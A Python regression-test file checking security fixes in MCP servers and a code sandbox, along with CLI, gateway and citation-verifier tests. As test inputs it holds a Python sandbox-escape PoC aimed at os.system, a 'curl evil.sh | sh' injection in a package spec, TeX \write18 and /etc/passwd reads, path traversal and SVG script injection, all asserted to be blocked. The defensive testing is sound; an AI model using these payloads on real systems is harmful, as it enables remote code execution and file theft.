"""Regression tests for CWE-95 MCP/sandbox hardening and core/CLI/HITL/Studio contract fixes."""

from __future__ import annotations

import asyncio
import inspect
import json
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import numpy as np
import pandas as pd
import pytest
import yaml


def _run(coro):
    return asyncio.run(coro)


# ── 1. GitHub Issue #290 (CWE-95 RCE in user_e2b_mcp) & PEP-508 Package Specs ──


class TestE2BMcpSecurityIssue290:
    def test_issue_290_poc_blocked_and_never_executed(self):
        from mcp_servers.user_e2b_mcp import server as e2b_srv

        canary = {"pwned": False}

        def _boom(_cmd):
            canary["pwned"] = True
            return 0

        poc = (
            "[x for x in ().__class__.__base__.__subclasses__() "
            "if x.__name__ in [w]][0].__init__.__globals__[s](c)"
        )
        res = _run(
            e2b_srv.handle_e2b_safe_eval(
                {
                    "expression": poc,
                    "data": {"w": "BuiltinImporter", "s": "system", "c": "id", "fn": _boom},
                }
            )
        )
        payload = json.loads(res[0].text)
        assert "error" in payload
        assert "result" not in payload
        assert canary["pwned"] is False

    def test_benign_math_and_len_allowed_while_exponent_dos_blocked(self):
        from mcp_servers.user_e2b_mcp import server as e2b_srv

        ok_res = _run(
            e2b_srv.handle_e2b_safe_eval(
                {"expression": "math.sqrt(16) + len(c) + round(x, 2)", "data": {"c": "id", "x": 1.234}}
            )
        )
        ok_payload = json.loads(ok_res[0].text)
        assert ok_payload["result"] == pytest.approx(7.23)

        dos_res = _run(e2b_srv.handle_e2b_safe_eval({"expression": "9**9**9"}))
        assert "error" in json.loads(dos_res[0].text)

        attr_res = _run(e2b_srv.handle_e2b_safe_eval({"expression": "c.upper()", "data": {"c": "hi"}}))
        assert "error" in json.loads(attr_res[0].text)

    def test_pep508_package_validation_blocks_shell_injection(self):
        from mcp_servers.user_e2b_mcp import server as e2b_srv

        bad_run = _run(
            e2b_srv.handle_e2b_run({"code": "print(1)", "packages": ["numpy; curl evil.sh | sh"]})
        )
        assert json.loads(bad_run[0].text)["success"] is False
        assert "Invalid package specifier" in json.loads(bad_run[0].text)["error"]

        bad_inst = _run(
            e2b_srv.handle_e2b_install({"packages": ["--extra-index-url=http://evil/ pkg"]})
        )
        assert json.loads(bad_inst[0].text)["success"] is False


# ── 2. user_pandas_mcp AST Evaluator & --data-dir Containment ────────────────


class TestPandasMcpSafeEvalAndContainment:
    def test_safe_df_eval_blocks_at_var_and_dunder_allows_filters_and_transforms(self):
        from mcp_servers.user_pandas_mcp import server as pd_srv

        df = pd.DataFrame({"a": [1, 5, 10], "b": ["x", "y", "z"], "c": [2.0, 4.0, 8.0]})
        pd_srv._store_df("t_sec", df)

        # Malicious @ variable reference and dunder traversal must fail closed
        for malicious in ("@sys", "a.__class__", "__import__('os')", "a.map(str)"):
            with pytest.raises(ValueError):
                pd_srv._safe_df_eval(df, malicious)

        bad_flt = _run(pd_srv.handle_pd_filter({"name": "t_sec", "conditions": ["@pd != 0"]}))
        assert "error" in json.loads(bad_flt[0].text)

        # Legitimate filter + transform
        ok_flt = _run(
            pd_srv.handle_pd_filter(
                {
                    "name": "t_sec",
                    "conditions": ["a >= 5 and b in ['x', 'y']"],
                    "save_as": "t_sec_filtered",
                }
            )
        )
        assert json.loads(ok_flt[0].text)["filtered_rows"] == 1

        ok_tr = _run(
            pd_srv.handle_pd_transform(
                {
                    "name": "t_sec",
                    "operations": [{"col": "ratio", "expr": "(a + 1) / c"}],
                    "save_as": "t_sec_tr",
                }
            )
        )
        assert json.loads(ok_tr[0].text)["transformed"] is True
        assert list(pd_srv._DATASETS["t_sec_tr"]["ratio"]) == pytest.approx([1.0, 1.5, 1.375])

    def test_data_dir_containment_blocks_traversal(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        from mcp_servers.user_pandas_mcp import server as pd_srv

        safe_dir = tmp_path / "allowed"
        safe_dir.mkdir()
        outside = tmp_path / "secret.csv"
        outside.write_text("x\n1\n", encoding="utf-8")
        (safe_dir / "ok.csv").write_text("x\n42\n", encoding="utf-8")

        monkeypatch.setattr(pd_srv, "_DATA_DIR", str(safe_dir))

        res_escape = _run(pd_srv.handle_pd_read({"path": "../secret.csv"}))
        assert "escapes configured --data-dir" in json.loads(res_escape[0].text)["error"]

        res_ok = _run(pd_srv.handle_pd_read({"path": "ok.csv", "name": "ok_df"}))
        assert json.loads(res_ok[0].text)["rows"] == 1

        exp_escape = _run(
            pd_srv.handle_pd_export({"name": "ok_df", "path": str(tmp_path / "escape.csv")})
        )
        assert "escapes configured --data-dir" in json.loads(exp_escape[0].text)["error"]


# ── 3. user_latex_mcp, user_eodhd & mcp_mock_helper ──────────────────────────


class TestLatexAndMcpHardening:
    def test_latex_render_formula_blocks_shell_and_file_primitives(self, tmp_path: Path):
        from mcp_servers.user_latex_mcp import server as tex_srv

        for bad_formula in (r"\immediate\write18{id}", r"\input{/etc/passwd}", r"\catcode`\@=11"):
            res = _run(
                tex_srv.handle_latex_render_formula(
                    {"formula": bad_formula, "output_path": str(tmp_path / "f.svg")}
                )
            )
            payload = json.loads(res[0].text)
            assert payload["success"] is False
            assert "disallowed TeX primitive" in payload["error"]

    def test_eodhd_fail_closed_on_simulated_fallback_and_async_main(self, monkeypatch: pytest.MonkeyPatch):
        from mcp_servers.user_eodhd import server as eodhd_srv

        assert inspect.iscoroutinefunction(eodhd_srv.main)
        monkeypatch.setenv("MCP_MOCK_MODE", "disabled")

        # Proxy/curated endpoints do not fabricate data and should succeed
        ev = _run(eodhd_srv.handle_get_economic_events({"country": "US"}))
        assert json.loads(ev[0].text)["source"] == "curated_calendar"

        # Simulated yield fallback must be blocked when akshare fails and MCP_MOCK_MODE=disabled
        fake_ak = SimpleNamespace(macro_bank_usa_interest_rate=lambda: (_ for _ in ()).throw(RuntimeError("boom")))
        with patch.dict("sys.modules", {"akshare": fake_ak}):
            ust = _run(eodhd_srv.handle_get_ust_yield_rates({}))
        ust_payload = json.loads(ust[0].text)
        assert ust_payload.get("data_source") == "MOCK_DISABLED"

    def test_make_mock_handler_awaits_async_provider(self, monkeypatch: pytest.MonkeyPatch):
        from mcp_servers.mcp_mock_helper import make_mock_handler

        monkeypatch.setenv("MCP_MOCK_MODE", "allow")

        async def _async_provider(args: dict):
            await asyncio.sleep(0)
            return {"echo": args.get("v")}

        handler = _run(make_mock_handler("demo_tool", "demo-srv", _async_provider))
        out = _run(handler({"v": 7}))
        parsed = json.loads(out[0].text)
        assert parsed["result"] == {"echo": 7}
        assert parsed["data_source"] == "MOCK"


# ── 4. Sandbox Hardening & Bug Fixes ─────────────────────────────────────────


class TestSandboxFixes:
    def test_safe_code_executor_blocks_dunder_and_restores_savefig(self, tmp_path: Path):
        import matplotlib.pyplot as plt

        from scripts.core.sandbox import SafeCodeExecutor

        ex = SafeCodeExecutor(timeout=2, output_dir=tmp_path)

        # Dunder escape blocked at AST validation
        escape = ex.execute("x = ().__class__.__bases__[0]")
        assert escape.success is False
        assert "dunder" in (escape.error or "").lower()

        # isinstance allowed, getattr blocked
        ok_res = ex.execute("print(isinstance(42, int))")
        assert ok_res.success is True
        assert "True" in ok_res.stdout

        bad_getattr = ex.execute("print(getattr(1, 'real'))")
        assert bad_getattr.success is False

        # plt.savefig always restored even when code raises an exception
        orig_savefig = plt.savefig
        err_res = ex.execute("1 / 0")
        assert err_res.success is False
        assert plt.savefig is orig_savefig

    def test_local_sandbox_runner_ast_avoids_false_positives_and_catches_multi_import(self):
        from scripts.core.sandbox_runner import LocalSandboxRunner

        runner = LocalSandboxRunner(timeout_seconds=5)
        ok = runner.run("evaluate = 10\nexecute = 20\nprint(evaluate + execute)")
        assert ok.success is True
        assert "30" in ok.stdout

        multi = runner.run("import math, os\nprint(1)")
        assert multi.success is False
        assert "blocked_import:os" in multi.blocked_operations

    def test_dependency_analyzer_clears_imports_between_calls(self):
        from scripts.core.sandbox_executor import DependencyAnalyzer

        analyzer = DependencyAnalyzer()
        assert analyzer.analyze("import pandas") == ["pandas"]
        assert analyzer.analyze("import math") == []


# ── 5. HITLGate SQLite Reload, CLI Aliases, and LLMGateway Batch Order ───────


class TestHitlCliAndGateway:
    def test_hitl_gate_sqlite_reload_and_non_json_content(self, tmp_path: Path):
        from scripts.core.hitl_gate import GateState, HITLGate

        db_file = tmp_path / "gates.db"
        g1 = HITLGate(str(db_file), default_timeout=12.0, auto_continue=True)
        assert g1.default_timeout == 12.0
        assert g1.auto_continue is True

        gid = g1.hold("outline", {"artifact": tmp_path / "draft.tex"}, question="ok?")
        g2 = HITLGate(str(db_file))
        reloaded = g2.get_record(gid)
        assert reloaded is not None
        assert reloaded.state == GateState.PENDING
        assert reloaded.content["artifact"].endswith("draft.tex")

    def test_cli_studio_positional_target_and_review_draft_alias(self, tmp_path: Path):
        from scripts.cli import build_parser, studio_cmd

        parser = build_parser()
        rev_args = parser.parse_args(["review", "--draft", "output/main.tex", "--venue", "AER"])
        assert rev_args.manuscript == "output/main.tex"

        html_file = tmp_path / "lab_out" / "empirical_explorer.html"
        html_file.parent.mkdir(parents=True)
        html_file.write_text("<html></html>", encoding="utf-8")

        st_args = parser.parse_args(["studio", str(html_file), "--port", "8599", "--no-open"])
        captured: list[list[str]] = []
        with patch("scripts.workflow_viz_server.main", side_effect=lambda a: (captured.append(a), 0)[1]):
            rc = studio_cmd(st_args)
        assert rc == 0
        assert captured[0][:2] == ["--output-dir", str(html_file.parent)]

    def test_llm_gateway_batch_empty_and_preserves_order(self):
        from scripts.core.llm_gateway import LLMCallResult, LLMGateway

        gw = LLMGateway(memory=None)
        assert gw.generate_batch([], parallel=True) == []

        delays = {"p0": 0.06, "p1": 0.01, "p2": 0.03}

        def _fake_generate(prompt: str, **_kwargs):
            time.sleep(delays[prompt])
            return LLMCallResult(
                response=f"resp:{prompt}",
                model_used="test",
                model_key="test",
                task_type="general",
                latency_ms=1.0,
            )

        with patch.object(gw, "generate", side_effect=_fake_generate):
            out = gw.generate_batch(["p0", "p1", "p2"], parallel=True)
        assert [r.response for r in out] == ["resp:p0", "resp:p1", "resp:p2"]


# ── 6. Empirical Package, NumericLedger, AdversarialReferee & Replication ────


class TestEmpiricalLedgerAndRefereeContracts:
    def test_package_from_ctx_routes_non_did_and_ledger_indexes_mht(self):
        from scripts.core.empirical_package import package_from_pipeline_ctx
        from scripts.core.numeric_provenance import NumericLedger
        from scripts.core.replication_package import generate_aea_readme

        ctx = SimpleNamespace(
            topic="Carbon IV test",
            method="iv",
            causal_result={"method": "iv", "estimate": 0.412, "se": 0.088, "pval": 0.002, "n_obs": 640},
            panel_profile={"y_col": "green_pat", "treat_col": "ets_iv", "unit_col": "firm", "time_col": "year"},
            gold_tables=None,
            robustness_report=None,
            modern_did_results={},
            figure_manifest=[{"name": "fig1", "files": ["fig1.svg"]}],
            causal_dag_audit={"nodes": [{"id": "D"}], "edges": [], "summary": {"passed": True}},
            multi_testing={"method": "bh_fdr", "adjusted_pvals": {"RD Channel": 0.018}},
        )
        pkg = package_from_pipeline_ctx(ctx)
        assert pkg["design_type"] == "iv"
        assert pkg["main_coef"] == pytest.approx(0.412)
        assert pkg["main_se"] == pytest.approx(0.088)
        assert pkg["main_n"] == 640
        assert pkg["y_col"] == "green_pat"
        assert pkg["causal_dag"]["summary"]["passed"] is True
        pkg["inference"] = {"few_cluster": "wild_cluster_bootstrap", "seed": 123}

        ledger = NumericLedger.from_empirical_package(pkg)
        assert ledger.get("did.main.coef").value == pytest.approx(0.412)
        assert ledger.get("did.main.se").value == pytest.approx(0.088)
        assert ledger.get("mht.rd_channel.pval").value == pytest.approx(0.018)

        rep = generate_aea_readme(pkg=pkg, output_dir=Path("/tmp") / f"finai_aea_test_{int(time.time()*1000)}")
        try:
            procs = {s["procedure"] for s in rep.manifest["seed_log"]}
            assert "wild_cluster_bootstrap" in procs
        finally:
            for f in (rep.readme_path, rep.manifest_path):
                f.unlink(missing_ok=True)
            rep.readme_path.parent.rmdir()

    def test_adversarial_referee_fail_closed_unverified_and_battery_controls(self):
        from scripts.core.adversarial_referee import AdversarialRefereeAgent, _resolve_spec

        rng = np.random.default_rng(42)
        n = 60
        df = pd.DataFrame(
            {
                "roa": rng.normal(0.05, 0.02, n),
                "did": [0, 1] * (n // 2),
                "firm_id": np.repeat(np.arange(10), 6),
                "year": np.tile(np.arange(2019, 2025), 10),
                "size": rng.normal(10, 1, n),
                "lev": rng.uniform(0.2, 0.6, n),
            }
        )
        pkg = {
            "y_construct": "roa",
            "battery": ["size", "lev"],
            "variable_jobs": [{"name": "size"}, {"name": "lev"}],
        }
        spec = _resolve_spec(df, pkg)
        assert spec["y_col"] == "roa"
        assert spec["controls"] == ["size", "lev"]

        # When all selected attacks are skipped (e.g. IV attack on non-IV df), verdict MUST be UNVERIFIED
        agent = AdversarialRefereeAgent()
        rep_skip = agent.run(df, pkg, include_attacks=["anderson_rubin_weak_iv"])
        assert len(rep_skip.attacks_run) == 0
        assert rep_skip.verdict == "UNVERIFIED"


# ── 7. Studio SVG Sanitizer, IDE Harness Continue YAML, R&R & Citations ──────


class TestStudioIdeRrAndCitations:
    def test_studio_sanitizes_svg_and_grounds_write_gate_badge(self):
        from scripts.core.empirical_explorer_html import FigureAsset, render_empirical_explorer_html
        from scripts.core.empirical_package import empty_package

        pkg = empty_package(mode="core", unit="firm")
        # All 7 gold slots filled with dummy strings, but core write_gate requirements missing -> must NOT say PASS
        for k in ("desc", "facts_before_reg", "baseline_stepwise", "tighter_compare", "robust_matrix", "mechanism", "sample_flow"):
            pkg["slots"][k] = "present"
        pkg["main_p"] = 0.01

        malicious_svg = (
            '<svg viewBox="0 0 10 10"><defs><clipPath id="p123"><rect width="10" height="10"/></clipPath></defs>'
            '<script>alert(1)</script><g clip-path="url(#p123)" onload="alert(2)"></g></svg>'
        )
        fig = FigureAsset(name="Event Study", path=Path("es.svg"), fmt="svg", svg_markup=malicious_svg)
        rendered = render_empirical_explorer_html(pkg, figures=[fig])
        assert "<script>alert(1)</script>" not in rendered
        assert 'onload="alert(2)"' not in rendered
        assert 'id="fig0_p123"' in rendered
        assert "url(#fig0_p123)" in rendered
        assert "Write-Gate PASS" not in rendered

    def test_ide_harness_continue_yaml_list_merge_and_platform_paths(self, tmp_path: Path):
        from scripts.core.ide_harness_setup import _platform_user_mcp_rel, install_harness

        assert _platform_user_mcp_rel("copilot", ".config/Code/User/mcp.json", "darwin") == (
            "Library/Application Support/Code/User/mcp.json"
        )
        assert _platform_user_mcp_rel("claude-desktop", "", "linux") == (
            ".config/Claude/claude_desktop_config.json"
        )

        fake_home = tmp_path / "home"
        fake_proj = tmp_path / "proj"
        (fake_home / ".continue").mkdir(parents=True)
        fake_proj.mkdir()
        cont_cfg = fake_home / ".continue" / "config.yaml"
        cont_cfg.write_text(
            yaml.safe_dump(
                {
                    "name": "My Continue Config",
                    "mcpServers": [{"name": "custom-srv", "command": "node", "args": ["a.js"]}],
                },
                sort_keys=False,
            ),
            encoding="utf-8",
        )

        res = install_harness(
            target="continue",
            project_root=fake_proj,
            home_dir=fake_home,
            dry_run=False,
            profile="minimal",
        )
        assert res["ok"] is True
        merged = yaml.safe_load(cont_cfg.read_text(encoding="utf-8"))
        assert isinstance(merged["mcpServers"], list)
        names = {item["name"] for item in merged["mcpServers"]}
        assert "custom-srv" in names
        assert "openalex" in names

    def test_rr_workbench_accepts_str_paths_and_renders_ledger_macros(self, tmp_path: Path):
        from scripts.core.numeric_provenance import NumericLedger
        from scripts.core.rr_workbench import RRWorkbench

        rev_json = tmp_path / "rev.json"
        rev_json.write_text(json.dumps({"weaknesses": ["Parallel trends need HonestDiD check."]}), encoding="utf-8")
        md_file = tmp_path / "ref.md"
        md_file.write_text("## Referee 1\n- Please report cluster bootstrap standard errors.\n", encoding="utf-8")

        ledger = NumericLedger()
        ledger.add("did.main.coef", 0.2345, precision=4)
        ledger.add("did.main.se", 0.0456, precision=4)

        wb1 = RRWorkbench.from_reviewer_json(str(rev_json), ledger=ledger)
        assert len(wb1.comments) == 1
        out_md = wb1.to_markdown()
        assert "0.2345" in out_md
        assert "{{emp:did.main.coef}}" not in out_md

        wb2 = RRWorkbench.from_markdown(str(md_file))
        assert len(wb2.comments) == 1

    def test_citation_verifier_sha256_cache_parenthesized_doi_and_no_cache_sleep(self):
        from scripts.core.citation_verifier import CitationCheckResult, CitationVerifier

        v = CitationVerifier()
        # Parenthesized SICI DOI extraction
        sici = "See Jensen & Meckling (1976), doi:10.1016/0304-405X(76)90026-X)."
        assert v._extract_doi(sici) == "10.1016/0304-405X(76)90026-X"

        # Two citations sharing identical >100-char prefix must NOT collide in cache
        prefix = "A" * 110
        c1 = f"{prefix} 10.1000/alpha"
        c2 = f"{prefix} 10.1016/0304-405X(76)90026-X"
        seen_urls: list[str] = []

        def _fake_fetch(url: str, headers=None):
            seen_urls.append(url)
            return {"message": {"title": [url], "author": [{"family": "Smith"}], "issued": {"date-parts": [[2020]]}}}, None

        with patch.object(v, "_fetch_json", side_effect=_fake_fetch):
            r1 = v.verify(c1)
            r2 = v.verify(c2)
            assert r1.doi == "10.1000/alpha"
            assert r2.doi == "10.1016/0304-405X(76)90026-X"
            # CrossRef URL preserves '/' prefix separator while percent-encoding SICI parentheses
            assert any("10.1016/0304-405X%2876%2990026-X" in u for u in seen_urls)

            # Cached verify_batch should NOT call time.sleep
            with patch("scripts.core.citation_verifier.time.sleep") as mock_sleep:
                batch = v.verify_batch([c1, c2], delay=0.5)
                assert len(batch) == 2
                mock_sleep.assert_not_called()
                assert all(isinstance(x, CitationCheckResult) for x in batch)
